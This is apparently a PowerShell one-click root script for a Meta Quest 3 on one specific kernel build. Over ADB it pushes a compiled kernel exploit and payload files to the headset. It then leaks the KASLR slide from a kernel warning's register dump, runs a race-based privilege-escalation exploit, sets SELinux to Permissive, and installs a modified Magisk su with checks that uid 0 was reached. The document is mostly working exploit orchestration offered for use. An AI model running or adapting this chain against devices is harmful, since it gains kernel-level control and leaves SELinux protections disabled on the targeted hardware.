<#
.SYNOPSIS
  One-click Cranberry root for a Meta Quest 3 on the verified build.

.DESCRIPTION
  Pushes the hardened exploit and cleaned runtime payload from this Release
  directory,
  leaks the KASLR slide with one tracepoint-filter probe, runs the exploit, and
  waits for the on-device Singularity Magisk payload and root session to
  finish.

  The run is runtime-only: it writes to /data, /data/local/tmp, /data/adb and
  tmpfs only. No partition is formatted, flashed, remounted or written. SELinux
  ends Permissive on purpose and is left that way. The exploit is one attempt
  per boot: reboot the headset before retrying after any probe/exploit run.

  Host work is batched to keep the flow fast: one shell call for the initial
  checks, one batched `adb push --sync` for staging (unchanged files are
  skipped), one shell call for the probe plus kernel-log tail, one for the
  exploit launch/wait/log, one for the root checks, and one multi-file pull.

.PARAMETER Serial
  ADB serial. Defaults to $env:ANDROID_SERIAL, then to adb's single Quest 3.

.PARAMETER PayloadDir
  Directory containing the runtime payload assets (the cleaned scripts and
  the device helper binaries). Defaults to payload/ next to this Release
  directory.

.PARAMETER ExploitPath
  Local path of the compiled aarch64 exploit binary. Defaults to out/wq7x_run
  next to this Release directory.
#>
[CmdletBinding()]
param(
    [string]$Serial = $env:ANDROID_SERIAL,
    [string]$PayloadDir,
    [string]$ExploitPath
)

$ErrorActionPreference = 'Stop'
# A second ROOT.bat window must never start a second probe or exploit: two
# copies racing on the same boot are the one reliable way to break the
# single-probe/one-attempt-per-boot rules. The OS releases this handle if the
# process is closed or killed.
$lockPath = Join-Path $env:TEMP 'cranberry-oneclick.lock'
try {
    $script:RunLock = [IO.File]::Open(
        $lockPath, [IO.FileMode]::OpenOrCreate, [IO.FileAccess]::ReadWrite, [IO.FileShare]::None
    )
} catch {
    Write-Host 'Another Cranberry ROOT.bat run is already active. Close it before retrying.' -ForegroundColor Yellow
    exit 1
}

$touched = $false

$ReleaseDir = Split-Path -Parent $PSScriptRoot
$Tmp = '/data/local/tmp'
$DeviceBuild = '53145330044500520'
$DeviceKernel = '5.10.252-ge3ce31dc3774'
$StaticCtype = [Convert]::ToUInt64('ffffffc009ee1d38', 16)
$MaxSlide = [Convert]::ToUInt64('3f0000000000', 16)
$SlideAlign = [uint64]0x200000
$HelperSha256 = '343771e9a7429ce899b42a13d004155a143fc460fdcccaeffcfca0a144013b82'
$ApkSha256 = 'bbf0a5ffa7f170f0a5304facab5b3968add50101e2aff09ecc0e6c9f61580e03'
$ExploitArgs = '1600 600 100 30000 200 20000 5000 100000 200 1 auto auto 1 1 8 1 5'

# Lightweight phase timing, printed with the final proof.
$script:Total = [Diagnostics.Stopwatch]::StartNew()
$script:Phase = [Diagnostics.Stopwatch]::new()
$timings = [ordered]@{}
function Start-Phase {
    $script:Phase.Restart()
}
function Complete-Phase([string]$Name) {
    $script:Phase.Stop()
    $timings[$Name] = $script:Phase.Elapsed.TotalSeconds
}

function Write-Step([string]$Text) {
    Write-Host ''
    Write-Host "== $Text ==" -ForegroundColor Cyan
}

function Find-Adb {
    $sdkRoots = @($env:ANDROID_HOME, $env:ANDROID_SDK_ROOT)
    if ($env:LOCALAPPDATA) {
        $sdkRoots += (Join-Path $env:LOCALAPPDATA 'Android\Sdk')
    }
    foreach ($sdkRoot in $sdkRoots) {
        if (-not $sdkRoot) { continue }
        $candidate = Join-Path $sdkRoot 'platform-tools\adb.exe'
        if (Test-Path -LiteralPath $candidate -PathType Leaf) { return $candidate }
    }
    $command = Get-Command adb.exe -ErrorAction SilentlyContinue
    if (-not $command) {
        $command = Get-Command adb -ErrorAction SilentlyContinue
    }
    if ($command) { return $command.Source }
    throw 'adb.exe was not found. Install Android platform-tools, add it to PATH, or set ANDROID_HOME/ANDROID_SDK_ROOT.'
}

$Adb = Find-Adb

function Resolve-AdbSerial {
    if ($script:Serial) { return $script:Serial }
    $lines = & $Adb devices 2>$null | Select-Object -Skip 1 |
        Where-Object { $_ -match '\sdevice(\s|$)' }
    $serials = @($lines | ForEach-Object { ($_ -split '\s+')[0] })
    if ($serials.Count -eq 0) {
        throw 'No ADB device is online. Connect USB, enable Wireless debugging, then retry.'
    }
    if ($serials.Count -eq 1) { return $serials[0] }
    foreach ($candidate in $serials) {
        $codename = (& $Adb -s $candidate shell getprop ro.product.device 2>$null | Out-String).Trim()
        if ($codename -eq 'eureka') { return $candidate }
    }
    throw ("Multiple ADB devices are online. Pass -Serial <serial>; the Quest 3 is the " +
        "'eureka' device. Found: " + ($serials -join ', '))
}

function Invoke-Adb {
    param(
        [Parameter(Mandatory)][string[]]$Arguments,
        [switch]$AllowFailure
    )
    $full = @()
    if ($script:Serial) { $full += @('-s', $script:Serial) }
    $full += $Arguments
    $previous = $ErrorActionPreference
    $ErrorActionPreference = 'Continue'
    try {
        $output = & $Adb @full 2>&1
        $code = $LASTEXITCODE
    } finally {
        $ErrorActionPreference = $previous
    }
    $text = (($output | ForEach-Object { "$_" }) -join "`n") -replace "`r", ''
    if ($code -ne 0 -and -not $AllowFailure) {
        throw "adb $($Arguments -join ' ') failed (rc=$code): $text"
    }
    return $text
}

function Sh([string]$Command) {
    return (Invoke-Adb -Arguments @('shell', ($Command -replace "`r", ''))).Trim()
}

function ShSoft([string]$Command) {
    return (Invoke-Adb -Arguments @('shell', ($Command -replace "`r", '')) -AllowFailure).Trim()
}

function Push-File([string]$Local, [string]$Remote) {
    if (-not (Test-Path -LiteralPath $Local)) {
        throw "Missing local payload: $Local"
    }
    Invoke-Adb -Arguments @('push', $Local, $Remote) | Out-Null
}

function File-Sha256([string]$Path) {
    return (Get-FileHash -LiteralPath $Path -Algorithm SHA256).Hash.ToLowerInvariant()
}

function Hex([uint64]$Value) {
    return ('0x{0:x}' -f $Value)
}

# Parse "TAG=value" lines emitted by the on-device shell batches.
function Get-Marked([string]$Text, [string]$Name) {
    if ($Text -match ("(?m)^" + [regex]::Escape($Name) + "=(.*)$")) {
        return $Matches[1].Trim()
    }
    return ''
}

# Return the text between two marker lines (used for the batched verify read).
function Get-Between([string]$Text, [string]$Begin, [string]$End) {
    if ($Text -match ("(?s)" + [regex]::Escape($Begin) + "\n(.*?)\n?" + [regex]::Escape($End))) {
        return $Matches[1].Trim()
    }
    return ''
}

# Return one "===NAME===" section from the batched su output.
function Get-MarkerSection([string]$Text, [string]$Name) {
    $m = [regex]::Match($Text, '(?ms)^===' + [regex]::Escape($Name) + '===\r?\n(.*?)(?=^===|\z)')
    if ($m.Success) { return $m.Groups[1].Value.Trim() }
    return ''
}

# Parse the newest helper-generated process_preds+0x6c8 WARN from a kernel-log
# tail. Mirrors the exploit parser: only blocks from Comm: wq7x_kprobe carrying
# x28 count. Returns the newest x28, its timestamp (MM-DD HH:MM:SS), and how
# many matching blocks ended.
function Get-FilterWarn([string]$LogText) {
    $last = $null
    $lastStamp = ''
    $block = $null
    $blocks = 0
    foreach ($line in ($LogText -split "`n")) {
        if ($line -match 'WARNING: CPU:') {
            if ($null -ne $block -and $block.HasPreds -and $block.HasComm -and $block.X28 -ne 0) {
                $last = $block.X28
                $lastStamp = $block.Stamp
                $blocks++
            }
            $stamp = ''
            if ($line -match '^(\d\d-\d\d \d\d:\d\d:\d\d)') { $stamp = $Matches[1] }
            $block = [pscustomobject]@{
                HasPreds = ($line -match 'process_preds\+0x6c8')
                HasComm  = ($line -match 'Comm: wq7x_kprobe')
                X28      = [uint64]0
                Stamp    = $stamp
            }
            continue
        }
        if ($null -eq $block) { continue }
        if ($line -match '---\[ end trace') {
            if ($block.HasPreds -and $block.HasComm -and $block.X28 -ne 0) {
                $last = $block.X28
                $lastStamp = $block.Stamp
                $blocks++
            }
            $block = $null
            continue
        }
        if ($line -match 'Comm: wq7x_kprobe') { $block.HasComm = $true }
        if ($line -match 'x28:\s*([0-9a-fA-F]{8,16})') {
            $block.X28 = [Convert]::ToUInt64($Matches[1], 16)
        }
    }
    if ($null -ne $block -and $block.HasPreds -and $block.HasComm -and $block.X28 -ne 0) {
        $last = $block.X28
        $lastStamp = $block.Stamp
        $blocks++
    }
    return [pscustomobject]@{ X28 = $last; Blocks = $blocks; Stamp = $lastStamp }
}

try {
    $Serial = Resolve-AdbSerial
    $script:Serial = $Serial

    Start-Phase
    Write-Step 'Checking the headset'
    $precheckCmd = @'
echo BOOT_ID=$(cat /proc/sys/kernel/random/boot_id)
echo DEVICE=$(getprop ro.product.device)
echo KERNEL=$(uname -r)
echo BUILD=$(getprop ro.build.version.incremental)
echo SHELL_ID=$(id)
echo ENFORCE=$(getenforce)
echo ENFORCE_RAW=$(cat /sys/fs/selinux/enforce)
echo SU_ID=$(timeout 10 su -c id 2>/dev/null)
echo PREV_BOOT=$(head -n 1 /data/local/tmp/cranberry_exploit.log 2>/dev/null)
echo PROCS_BEGIN
ps -A -o pid,args
echo PROCS_END
'@
    $pre = Sh $precheckCmd

    $bootId = Get-Marked $pre 'BOOT_ID'
    if (-not $bootId) { throw 'Could not read the boot id through ADB.' }
    $device = Get-Marked $pre 'DEVICE'
    if ($device -ne 'eureka') {
        throw "Cranberry is Quest 3 (eureka) only; this headset reports '$device'."
    }
    $kernel = Get-Marked $pre 'KERNEL'
    if ($kernel -ne $DeviceKernel) {
        throw "Cranberry is calibrated for $DeviceKernel only; this headset runs '$kernel'. Refusing to guess addresses."
    }
    $build = Get-Marked $pre 'BUILD'
    if ($build -ne $DeviceBuild) {
        throw "Cranberry requires build $DeviceBuild; this headset is on '$build'. Refusing to guess addresses."
    }
    Write-Host "  Quest 3 - kernel $kernel - build $build - boot $bootId"

    $shellIdentity = Get-Marked $pre 'SHELL_ID'
    $suId = Get-Marked $pre 'SU_ID'
    if ($shellIdentity -match 'uid=0' -or $suId -match 'uid=0') {
        Write-Host ''
        Write-Host 'Root is already active on this boot. Nothing to do.' -ForegroundColor Green
        Write-Host (($suId -split "`n" | Select-Object -First 1))
        exit 0
    }

    # The exploit is a one-shot path per boot. If a previous run on this boot
    # already started it, refuse rather than racing a second credential swap.
    $prevBootLine = Get-Marked $pre 'PREV_BOOT'
    if ($prevBootLine -match ("BOOT_ID actual=" + [regex]::Escape($bootId))) {
        throw "An exploit run is already recorded for this boot ($bootId). Reboot the headset before retrying."
    }

    # Stage 2 clears enforcing by decrementing the packed selinux_state word
    # from 0x01010001 to 0x01010000. Starting from Permissive (0x01010000)
    # would decrement to 0x0100ffff and turn the enforcing byte back on.
    $enforce = Get-Marked $pre 'ENFORCE'
    $enforceRaw = Get-Marked $pre 'ENFORCE_RAW'
    if ($enforce -ne 'Enforcing' -or $enforceRaw -ne '1') {
        throw "SELinux is '$enforce' (raw=$enforceRaw) before the exploit. Cranberry must start from Enforcing on a fresh boot; reboot the headset and retry."
    }

    $procs = ''
    if ($pre -match '(?s)PROCS_BEGIN\n(.*?)\nPROCS_END') { $procs = $Matches[1] }
    $busy = @()
    foreach ($line in ($procs -split "`n")) {
        if ($line -match 'wq7x_run|wq7x_kprobe') {
            $busy += $line.Trim()
        }
    }
    if ($busy.Count -gt 0) {
        throw ("Another probe or exploit is already running: " + ($busy -join '; ') + '. Wait for it to finish or reboot.')
    }
    Complete-Phase 'precheck'

    if (-not $PayloadDir) { $PayloadDir = Join-Path $ReleaseDir 'payload' }
    $PayloadDir = [IO.Path]::GetFullPath($PayloadDir)
    if (-not (Test-Path -LiteralPath $PayloadDir)) {
        throw "Runtime payload directory not found: $PayloadDir. Pass -PayloadDir explicitly."
    }
    if (-not $ExploitPath) { $ExploitPath = Join-Path $ReleaseDir 'out/wq7x_run' }
    $ExploitPath = [IO.Path]::GetFullPath($ExploitPath)
    if (-not (Test-Path -LiteralPath $ExploitPath)) {
        throw "Exploit binary not found: $ExploitPath. Build it first with build.ps1 or pass -ExploitPath explicitly."
    }

    # Remote name -> local file. The exploit and helper are pushed under their
    # local basenames and renamed on device so the whole set can ride in one
    # batched `adb push --sync` call.
    $assets = [ordered]@{
        'wq7x_run'               = $ExploitPath
        'wq7x_kprobe'            = (Join-Path $PayloadDir 'filterprobe2')
        'cranberry_payload.sh'   = (Join-Path $PayloadDir 'cranberry_payload.sh')
        'session.sh'             = (Join-Path $PayloadDir 'session.sh')
        'singularity_magisk.sh'  = (Join-Path $PayloadDir 'singularity_magisk.sh')
        'guard.sh'               = (Join-Path $PayloadDir 'guard.sh')
        'librootbeer_su.so'      = (Join-Path $PayloadDir 'librootbeer_su.so')
        'singularity-Magisk.apk' = (Join-Path $PayloadDir 'singularity-Magisk.apk')
        'asuid'                  = (Join-Path $PayloadDir 'asuid')
        'submount'               = (Join-Path $PayloadDir 'submount')
        'fixdir'                 = (Join-Path $PayloadDir 'fixdir')
        'rb_daemon'              = (Join-Path $PayloadDir 'rb_daemon')
        'rb_su'                  = (Join-Path $PayloadDir 'rb_su')
    }

    $localHashes = [ordered]@{}
    foreach ($name in $assets.Keys) {
        $localPath = $assets[$name]
        if (-not (Test-Path -LiteralPath $localPath)) {
            throw "Missing payload asset for $name : $localPath"
        }
        $localHashes[$name] = File-Sha256 $localPath
    }
    $helperHash = $localHashes['wq7x_kprobe']
    $apkHash = $localHashes['singularity-Magisk.apk']
    $exploitHash = $localHashes['wq7x_run']
    if ($helperHash -ne $HelperSha256) {
        throw "filterprobe2 SHA-256 mismatch: $helperHash (expected $HelperSha256)"
    }
    if ($apkHash -ne $ApkSha256) {
        throw "singularity-Magisk.apk SHA-256 mismatch: $apkHash (expected $ApkSha256)"
    }
    $magic = [IO.File]::ReadAllBytes($ExploitPath)
    if ($magic.Length -lt 4 -or $magic[0] -ne 0x7f -or $magic[1] -ne 0x45 -or $magic[2] -ne 0x4c -or $magic[3] -ne 0x46) {
        throw "Exploit binary is not an ELF executable: $ExploitPath"
    }
    Write-Host "  helper SHA-256 $helperHash"
    Write-Host "  manager APK SHA-256 $apkHash"
    Write-Host "  exploit SHA-256 $exploitHash"

    Start-Phase
    Write-Step 'Staging the Cranberry assets'
    $pushed = $false
    try {
        $pushArgs = @('push', '--sync') + @($assets.Values) + @("$Tmp/")
        $pushOut = Invoke-Adb -Arguments $pushArgs
        $pushed = $true
        $pushSummary = [regex]::Matches($pushOut, '(\d+) files? pushed, (\d+) skipped')
        if ($pushSummary.Count -gt 0) {
            $lastSummary = $pushSummary[$pushSummary.Count - 1]
            Write-Host ("  push --sync: {0} pushed, {1} skipped (already current)" -f $lastSummary.Groups[1].Value, $lastSummary.Groups[2].Value)
        } else {
            Write-Host "  push --sync: $($assets.Count) assets staged in $Tmp"
        }
    } catch {
        Write-Host '  adb push --sync unavailable; falling back to per-file pushes.' -ForegroundColor Yellow
    }
    if (-not $pushed) {
        foreach ($name in $assets.Keys) {
            $local = $assets[$name]
            Push-File -Local $local -Remote ("$Tmp/" + (Split-Path -Leaf $local))
        }
    }

    $renameLines = @()
    foreach ($name in $assets.Keys) {
        $leaf = Split-Path -Leaf $assets[$name]
        if ($leaf -ne $name) {
            $renameLines += "mv -f $leaf $name || echo STAGE_MV_FAIL_$name"
        }
    }
    $stageCmd = @'
cd /data/local/tmp || exit 1
__RENAME__
chmod 0777 /data/local/tmp 2>/dev/null
mkdir -p /data/local/tmp/rb 2>/dev/null
chmod 0777 /data/local/tmp/rb 2>/dev/null
chmod 755 wq7x_run wq7x_kprobe cranberry_payload.sh session.sh singularity_magisk.sh guard.sh asuid submount fixdir rb_daemon rb_su
chmod 644 librootbeer_su.so singularity-Magisk.apk
rm -f cranberry_exploit.log cranberry_kaslr.log test_payload_result session.log rootbeer_payload_result rootbeer_result rootbeer_daemon.log rootbeer_guard.log
: > session.log
: > rootbeer_payload_result
: > rootbeer_result
: > rootbeer_daemon.log
: > rootbeer_guard.log
chmod 0666 session.log rootbeer_payload_result rootbeer_result rootbeer_daemon.log rootbeer_guard.log
echo STAGE_DONE
'@
    $stageCmd = $stageCmd.Replace('__RENAME__', ($renameLines -join "`n"))
    $stageOut = Sh $stageCmd
    if ($stageOut -notmatch 'STAGE_DONE' -or $stageOut -match 'STAGE_MV_FAIL') {
        throw "Staging failed on the device: $stageOut"
    }

    $hashCmd = "cd $Tmp; sha256sum " + (($assets.Keys) -join ' ')
    $hashOut = Sh $hashCmd
    $remoteHashes = @{}
    foreach ($line in ($hashOut -split "`n")) {
        if ($line -match '^([0-9a-fA-F]{64})\s+(.+)$') {
            $remoteHashes[$Matches[2].Trim()] = $Matches[1].ToLowerInvariant()
        }
    }
    foreach ($name in $assets.Keys) {
        if ($remoteHashes[$name] -ne $localHashes[$name]) {
            throw "Staged hash mismatch for $Tmp/${name}: got '$($remoteHashes[$name])' expected $($localHashes[$name])"
        }
    }
    Write-Host "  All $($assets.Count) staged hashes match on the device." -ForegroundColor Green
    Complete-Phase 'staging'

    Start-Phase
    Write-Step 'Leaking the KASLR slide with one filter probe'
    $touched = $true
    $probeCmd = @'
echo PROBE_START=$(date '+%m-%d %H:%M:%S')
cd /data/local/tmp || exit 1
timeout -k 2 30 ./wq7x_kprobe >cranberry_kaslr.log 2>&1
echo FILTERPROBE_RC=$?
echo ===KERNEL_TAIL===
logcat -b kernel -d -t 512
'@
    $probeOut = Sh $probeCmd
    $probeRc = Get-Marked $probeOut 'FILTERPROBE_RC'
    if ($probeRc -ne '0') {
        throw "The filter probe did not exit cleanly (FILTERPROBE_RC=$probeRc). Reboot the headset before retrying."
    }
    $probeStart = Get-Marked $probeOut 'PROBE_START'
    $tailText = ''
    if ($probeOut -match '(?s)===KERNEL_TAIL===\n(.*)$') { $tailText = $Matches[1] }
    $after = Get-FilterWarn $tailText
    if ($after.Blocks -lt 1 -or $null -eq $after.X28 -or -not $after.Stamp) {
        throw ("The single filter probe produced no fresh process_preds+0x6c8 WARN " +
            "(matching blocks in kernel tail=$($after.Blocks), $probeRc). " +
            'Tracefs may be disabled or the kernel log tail may have rolled; reboot, reconnect ADB and retry.')
    }
    if (-not $probeStart) {
        throw 'Could not read the probe start time from the device. Reboot the headset before retrying.'
    }
    if ($after.Stamp -lt $probeStart) {
        throw ("The newest helper WARN ($($after.Stamp)) predates this probe ($probeStart); " +
            'no fresh WARN was produced. Reboot the headset before retrying.')
    }
    $x28 = [uint64]$after.X28
    if ($x28 -le $StaticCtype) {
        throw "Fresh WARN x28 $(Hex $x28) is below static _ctype $(Hex $StaticCtype). Reboot before retrying."
    }
    $slide = [uint64]($x28 - $StaticCtype)
    if (($slide % $SlideAlign) -ne 0) {
        throw "The slide is not 2 MiB aligned: $(Hex $slide). Reboot before retrying."
    }
    if ($slide -eq 0 -or $slide -gt $MaxSlide) {
        throw "The slide is not plausible: $(Hex $slide). Reboot before retrying."
    }
    Write-Host "  fresh WARN at $($after.Stamp) blocks=$($after.Blocks) x28=$(Hex $x28) slide=$(Hex $slide)"
    Write-Host "  static _ctype=$(Hex $StaticCtype)"
    Complete-Phase 'probe'

    Start-Phase
    Write-Step 'Running the hardened exploit (one attempt)'
    $exploitCmd = @'
cd /data/local/tmp || exit 1
rm -f cranberry_exploit.log
setsid sh -c './wq7x_run __ARGS__ >cranberry_exploit.log 2>&1; echo EXPLOIT_RC=$? >>cranberry_exploit.log' >/dev/null 2>&1 </dev/null &
echo EXPLOIT_STARTED=$!
# Leave the race window undisturbed. The earlier host flow slept 2 s before its
# first poll; polling on the device right away spawns processes that can
# preempt the timing-sensitive pinned workers and degrade the race hit rate.
sleep 2
timeout 900 sh -c 'while ! grep -q CRANBERRY_PAYLOAD_DONE cranberry_exploit.log 2>/dev/null && ! grep -q EXPLOIT_RC cranberry_exploit.log 2>/dev/null; do sleep 0.2; done'
cat cranberry_exploit.log
'@
    $exploitCmd = $exploitCmd.Replace('__ARGS__', $ExploitArgs)
    $exploitOut = Sh $exploitCmd
    $logText = (($exploitOut -split "`n") | Where-Object { $_ -notmatch '^EXPLOIT_STARTED=' }) -join "`n"
    $payloadRc = $null
    if ($logText -match 'CRANBERRY_PAYLOAD_DONE rc=(\d+)') {
        $payloadRc = $Matches[1]
    }
    if ($null -eq $payloadRc) {
        $lastLines = (($logText -split "`n") | Where-Object { $_ } | Select-Object -Last 12) -join "`n"
        throw "The exploit/payload did not finish or exited without its done marker. Last device output:`n$lastLines"
    }
    if ($payloadRc -ne '0') {
        throw "The Cranberry payload returned rc=$payloadRc. Reboot before retrying."
    }
    if ($logText -notmatch 'SESSION_RC=0') {
        throw 'The payload bridge finished without SESSION_RC=0. Reboot before retrying.'
    }
    if ($logText -notmatch 'STAGE1_LEAK' -or $logText -notmatch 'STAGE2_FINAL_ARMED') {
        throw 'The exploit log is missing stage-1/stage-2 markers. Reboot before retrying.'
    }
    if ($logText -notmatch ("(?m)^KASLR slide=" + [regex]::Escape((Hex $slide)) + ' ')) {
        throw "The exploit did not use the slide derived from the fresh WARN ($(Hex $slide)). Reboot before retrying."
    }
    if ($logText -notmatch 'CapEff:\s*000001ffffffffff') {
        throw 'The payload bridge did not report the full capability set (CapEff=000001ffffffffff).'
    }
    if ($logText -notmatch '(?m)^BRIDGE_ENFORCE_RAW=0$' -or $logText -notmatch '(?m)^BRIDGE_GETENFORCE_AFTER=Permissive$') {
        throw 'The payload bridge did not report SELinux permissive after the session.'
    }

    Write-Host ''
    Write-Host '--- exploit and payload proof (from device) ---'
    foreach ($line in ($logText -split "`n")) {
        if ($line -match '^(BOOT_ID|KASLR_LOGCAT|KASLR slide=|STAGE1_HIT|STAGE1_LEAK|STAGE2_PREP_HIT|STAGE2_FINAL_ARMED|STAGE2_FINAL_HIT|ROOT_RESULT|===== cranberry payload bridge =====|CRANBERRY_PAYLOAD_START|BRIDGE_PID=|uid=0\(root\)|CapEff:|BRIDGE_ENFORCE_RAW=|BRIDGE_GETENFORCE=|BRIDGE_CONTEXT=|SESSION_RC=|BRIDGE_ENFORCE_AFTER_RAW=|BRIDGE_GETENFORCE_AFTER=|CRANBERRY_PAYLOAD_DONE|EXPLOIT_RC=)') {
            Write-Host "  $line"
        }
    }
    Complete-Phase 'payload'

    Start-Phase
    Write-Step 'Verifying real root, Magisk su and the full manager'
    $stateCmd = @'
echo ===META_BEGIN===
echo BOOT_ID=$(cat /proc/sys/kernel/random/boot_id)
echo ENFORCE=$(getenforce)
echo ENFORCE_RAW=$(cat /sys/fs/selinux/enforce)
ls -l /system/bin/su /system/bin/magisk 2>/dev/null
echo ===META_END===
echo ===RESULT_BEGIN===
cat /data/local/tmp/rootbeer_result 2>/dev/null
echo ===RESULT_END===
echo ===PAYLOAD_RESULT_BEGIN===
cat /data/local/tmp/rootbeer_payload_result 2>/dev/null
echo ===PAYLOAD_RESULT_END===
echo ===SESSION_LOG_BEGIN===
cat /data/local/tmp/session.log 2>/dev/null
echo ===SESSION_LOG_END===
'@
    $stateOut = Sh $stateCmd
    $meta = Get-Between $stateOut '===META_BEGIN===' '===META_END==='

    $finalBoot = Get-Marked $meta 'BOOT_ID'
    if ($finalBoot -ne $bootId) { throw 'The headset rebooted during the run. Start again on the new boot.' }

    $enforce = Get-Marked $meta 'ENFORCE'
    $enforceRaw = Get-Marked $meta 'ENFORCE_RAW'
    if ($enforce -ne 'Permissive' -or $enforceRaw -ne '0') {
        throw "SELinux is not Permissive at the end: getenforce=$enforce raw=$enforceRaw"
    }

    if ($meta -notmatch '/system/bin/su' -or $meta -notmatch '/system/bin/magisk') {
        throw "/system/bin/su or /system/bin/magisk is missing:`n$meta"
    }
    $suPaths = (($meta -split "`n") | Where-Object { $_ -match '^-' } | Select-Object -First 2) -join "`n"

    $rootChecks = @'
echo ===SU_ID===
id
echo ===MAGISKD===
pidof magiskd
echo ===MAGISK_VER===
/debug_ramdisk/magisk64 -c 2>/dev/null
echo ===PM_PATH===
P=$(pm path com.singularity.magisk | sed -n s/^package://p | head -n 1)
echo MGR_PATH=$P
echo ===DUMP===
dumpsys package com.singularity.magisk
echo ===PKG_UID===
pm list packages -U com.singularity.magisk
echo ===MGR_SHA===
sha256sum $P
'@
    $rootOut = Sh ("su -c '" + $rootChecks + "' 2>/dev/null")
    $suId = Get-MarkerSection $rootOut 'SU_ID'
    if ($suId -notmatch 'uid=0') { throw "su did not answer as uid 0: $suId" }
    if ($suId -notmatch 'context=u:r:magisk:s0') { throw "su answered uid 0 outside the Magisk domain: $suId" }

    $magiskd = Get-MarkerSection $rootOut 'MAGISKD'
    if (-not $magiskd) { throw 'su answered as uid 0 but magiskd is not running.' }
    $magiskVer = Get-MarkerSection $rootOut 'MAGISK_VER'
    if ($magiskVer -notmatch '1db2ceaf') { throw "Magisk version is not the expected Singularity build: '$magiskVer'" }

    $mgrPath = Get-MarkerSection $rootOut 'PM_PATH'
    if ($mgrPath -match '^MGR_PATH=(.+)$') { $mgrPath = $Matches[1].Trim() } else { $mgrPath = '' }
    if (-not $mgrPath) { throw 'The Magisk manager package is not installed (pm path returned no package).' }

    $mgrDump = Get-MarkerSection $rootOut 'DUMP'
    $mgrVcode = 0
    $mgrVname = ''
    if ($mgrDump -match 'versionCode=(\d+)') { $mgrVcode = [int]$Matches[1] }
    if ($mgrDump -match 'versionName=([^\s]+)') { $mgrVname = $Matches[1] }
    if ($mgrVcode -lt 30700 -or $mgrVname -ne '1db2ceaf') {
        throw "The Magisk manager is not the full Singularity build (versionCode=$mgrVcode versionName=$mgrVname)."
    }

    $pkgUidText = Get-MarkerSection $rootOut 'PKG_UID'
    if ($pkgUidText -notmatch 'uid:(\d+)') { throw "Could not read the Magisk manager app UID: '$pkgUidText'" }
    $appUid = $Matches[1]

    $mgrHashLine = Get-MarkerSection $rootOut 'MGR_SHA'
    if ($mgrHashLine -notmatch '^([0-9a-fA-F]{64})\s+') {
        throw "Could not hash the installed manager APK at $mgrPath : '$mgrHashLine'"
    }
    $mgrHash = $Matches[1].ToLowerInvariant()
    if ($mgrHash -ne $ApkSha256) {
        throw "The installed manager APK is not the full 6 MB Singularity APK (sha256=$mgrHash, expected $ApkSha256; a stub is 82 KB)."
    }

    $appSu = ShSoft "timeout 20 su -c '/data/local/tmp/asuid $appUid /system/bin/su -c `"id -u`"' 2>/dev/null"
    if ($appSu.Trim() -ne '0') {
        throw "App-UID su failed for manager uid ${appUid}: '$appSu'"
    }

    $resultText = Get-Between $stateOut '===RESULT_BEGIN===' '===RESULT_END==='
    foreach ($needle in @('ROOTBEER_RESULT=1', 'payload_rc=0', 'enforce=0', 'root_backend=magisk',
                          'manager=com.singularity.magisk', 'enforce_final=0')) {
        if ($resultText -notmatch ('(?m)^' + [regex]::Escape($needle) + '$')) {
            throw "rootbeer_result is missing '$needle':`n$resultText"
        }
    }
    $payloadResult = Get-Between $stateOut '===PAYLOAD_RESULT_BEGIN===' '===PAYLOAD_RESULT_END==='
    if ($payloadResult -notmatch '(?m)^sl_magisk_pm=(ok|up_to_date)') {
        throw "The payload did not install or validate the full manager:`n$payloadResult"
    }
    if ($payloadResult -notmatch '(?m)^sl_magisk=(ok|already_active)') {
        throw "The Magisk payload did not report success:`n$payloadResult"
    }
    $sessionLog = Get-Between $stateOut '===SESSION_LOG_BEGIN===' '===SESSION_LOG_END==='
    foreach ($needle in @('SESSION_DONE', 'app_uid_su=0', 'app_uid_su_rc=0', 'root_backend=magisk',
                          'FINAL_ENFORCE=Permissive raw=0')) {
        if ($sessionLog -notmatch [regex]::Escape($needle)) {
            throw "session.log is missing '$needle'. Tail:`n" + (($sessionLog -split "`n" | Select-Object -Last 25) -join "`n")
        }
    }
    if ($sessionLog -match 'WARNING: Magisk manager package com\.singularity\.magisk not found') {
        throw 'session.log still reports the Magisk manager package missing.'
    }

    Write-Host $suId
    Write-Host "  boot=$finalBoot (unchanged)"
    Write-Host "  magiskd=$magiskd version=$magiskVer"
    Write-Host "  selinux=$enforce raw=$enforceRaw"
    Write-Host "  /system/bin/su and /system/bin/magisk: $(($suPaths -split "`n" | Select-Object -First 1))"
    Write-Host "  manager=$mgrPath"
    Write-Host "  manager versionCode=$mgrVcode versionName=$mgrVname uid=$appUid sha256=$mgrHash"
    Write-Host "  app-UID su ($appUid): $($appSu.Trim())"
    Write-Host '  rootbeer_result: payload_rc=0 root_backend=magisk manager=com.singularity.magisk enforce_final=0'
    Write-Host '  session.log: SESSION_DONE app_uid_su=0 app_uid_su_rc=0 FINAL_ENFORCE=Permissive raw=0'
    Complete-Phase 'verify'

    Start-Phase
    $logDir = Join-Path $env:TEMP ('cranberry-oneclick-' + (Get-Date -Format 'yyyyMMdd-HHmmss'))
    try {
        New-Item -ItemType Directory -Path $logDir -Force | Out-Null
        $remoteLogs = @('cranberry_exploit.log', 'cranberry_kaslr.log', 'session.log',
                        'rootbeer_result', 'rootbeer_payload_result', 'rootbeer_guard.log',
                        'rootbeer_daemon.log') | ForEach-Object { "$Tmp/$_" }
        Invoke-Adb -Arguments (@('pull') + $remoteLogs + @($logDir)) -AllowFailure | Out-Null
        Write-Host "  Logs copied to $logDir"
    } catch {
        Write-Host "  WARNING: could not copy logs locally: $($_.Exception.Message)" -ForegroundColor Yellow
    }
    Complete-Phase 'logs'

    $totalSec = $script:Total.Elapsed.TotalSeconds
    $parts = @()
    foreach ($key in $timings.Keys) { $parts += ("$key {0:N1}s" -f $timings[$key]) }
    $parts += ("total {0:N1}s" -f $totalSec)
    Write-Host ("  timing: " + ($parts -join ', '))

    Write-Host ''
    Write-Host 'SUCCESS: real uid=0, Magisk su, app-UID su and the full Singularity Magisk manager are active; SELinux remains Permissive. No partition was written.' -ForegroundColor Green
    exit 0
} catch {
    Write-Host ''
    Write-Host "FAILED: $($_.Exception.Message)" -ForegroundColor Red
    if ($touched) {
        try {
            $tail = ShSoft "tail -n 25 $Tmp/cranberry_exploit.log 2>/dev/null"
            if ($tail) {
                Write-Host '--- device exploit log tail ---'
                Write-Host $tail
            }
        } catch { }
        Write-Host 'A probe or exploit ran on this boot. Reboot the headset before retrying.' -ForegroundColor Yellow
    } else {
        Write-Host 'No probe or exploit was run on the device.' -ForegroundColor Yellow
    }
    exit 1
}
